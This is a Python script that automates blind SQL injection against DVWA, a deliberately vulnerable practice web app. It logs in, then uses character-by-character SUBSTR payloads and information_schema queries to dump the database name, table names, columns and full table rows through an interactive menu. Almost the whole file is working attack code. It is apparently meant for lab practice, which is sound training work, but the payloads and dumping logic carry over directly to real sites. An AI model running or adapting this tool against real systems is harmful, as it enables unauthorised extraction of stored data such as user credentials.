#!/usr/bin/env python3

import requests
import re
import sys
import string


class DVWAAutomator:

    def __init__(self, base_url):
        self.base = base_url.rstrip("/")
        self.login_url = self.base + "/login.php"
        self.blind_url = self.base + "/vulnerabilities/sqli_blind/"

        self.session = requests.Session()
        self.headers = {
            "User-Agent": "Mozilla/5.0",
            "Content-Type": "application/x-www-form-urlencoded",
        }

    def initialize_session(self):
        print("[*] Login...")
        self.session.get(self.base + "/", headers=self.headers)

    def get_login_token(self):
        r = self.session.get(self.login_url, headers=self.headers)
        match = re.search(r"name='user_token' value='([a-f0-9]+)'", r.text)
        if not match:
            print("[-] CSRF token not found.")
            sys.exit(1)
        return match.group(1)

    def login(self, username, password):
        self.initialize_session()
        token = self.get_login_token()

        print(f"[*] Login as user: {username}...")
        data = {
            "username": username,
            "password": password,
            "Login": "Login",
            "user_token": token
        }

        r = self.session.post(self.login_url, data=data, headers=self.headers)

        if "Login :: Damn Vulnerable Web Application" in r.text:
            print("[-] Invalid login. Check credentials.")
            return False

        print("[+] SUCCESSFUL LOGIN")
        return True

    def request_success(self, payload):
        params = {"id": payload, "Submit": "Submit"}
        r = self.session.get(self.blind_url, params=params)
        return "User ID exists" in r.text

    def extract_single_value(self, query):
        extracted = ""
        charset = string.ascii_lowercase + string.digits + "._-@"

        for pos in range(1, 32):
            found = False
            for char in charset:
                payload = f"1' AND (SUBSTR(({query}),{pos},1)='{char}')-- -"
                if self.request_success(payload):
                    extracted += char
                    sys.stdout.write(f"\r[+] Extracting: {extracted}")
                    sys.stdout.flush()
                    found = True
                    break
            if not found:
                break
        print("")
        return extracted

    def extract_list(self, query, description, silent=False):
        if not silent: print(f"[*] Getting list of {description}...")
        results = []
        charset = string.ascii_lowercase + string.digits + "._-@"

        for row in range(0, 20):
            current_item = ""
            for pos in range(1, 32):
                found = False
                for char in charset:
                    payload = f"1' AND (SUBSTR(({query} LIMIT {row},1),{pos},1)='{char}')-- -"
                    if self.request_success(payload):
                        current_item += char
                        found = True
                        break
                if not found:
                    break

            if current_item == "":
                break
            if not silent: print(f"    -> {description} found: {current_item}")
            results.append(current_item)

        return results

    def auto_dump(self, table_name):
        print(f"\n[*] Starting table extraction: {table_name}")

        col_query = f"SELECT column_name FROM information_schema.columns WHERE table_name='{table_name}'"
        columns = self.extract_list(col_query, "Column", silent=False)

        if not columns:
            print(f"[-] No columns could be obtained for the table {table_name}.")
            return

        print(f"[*] Extracting data from the columns: {', '.join(columns)}")
        col_concat = f"CONCAT_WS('-', {', '.join(columns)})"
        data_query = f"SELECT {col_concat} FROM {table_name}"

        data_rows = self.extract_list(data_query, "Data row", silent=False)

        print(f"\n[!] FINAL RESULT - TABLE: {table_name}")
        print("-" * 50)
        print(" | ".join(columns))
        print("-" * 50)
        for row in data_rows:
            print(row.replace("-", " | "))
        print("-" * 50)

    def menu(self):
        while True:
            print("\n--- SQLi OPERATION MENU---")
            print("1. DB name")
            print("2. Current DB table names")
            print("3. Dump table")
            print("4. Exit")

            op = input("\nChoose an option: ")

            if op == "1":
                db = self.extract_single_value("DATABASE()")
                print(f"[!] DB: {db}")
            elif op == "2":
                db = self.extract_single_value("DATABASE()")
                q = f"SELECT table_name FROM information_schema.tables WHERE table_schema='{db}'"
                self.extract_list(q, "Tabla")
            elif op == "3":
                t = input("Table name to extract: ")
                self.auto_dump(t)
            elif op == "4":
                break


if __name__ == "__main__":
    if len(sys.argv) != 4:
        print(f"Use: python3 {sys.argv[0]} <URL> <USERNAME> <PASSWORD>")
        print(f"Example: python3 {sys.argv[0]} http://192.168.1.10:8080 admin password")
        sys.exit(1)

    base_url, user, pwd = sys.argv[1], sys.argv[2], sys.argv[3]
    scanner = DVWAAutomator(base_url)

    if scanner.login(user, pwd):
        scanner.menu()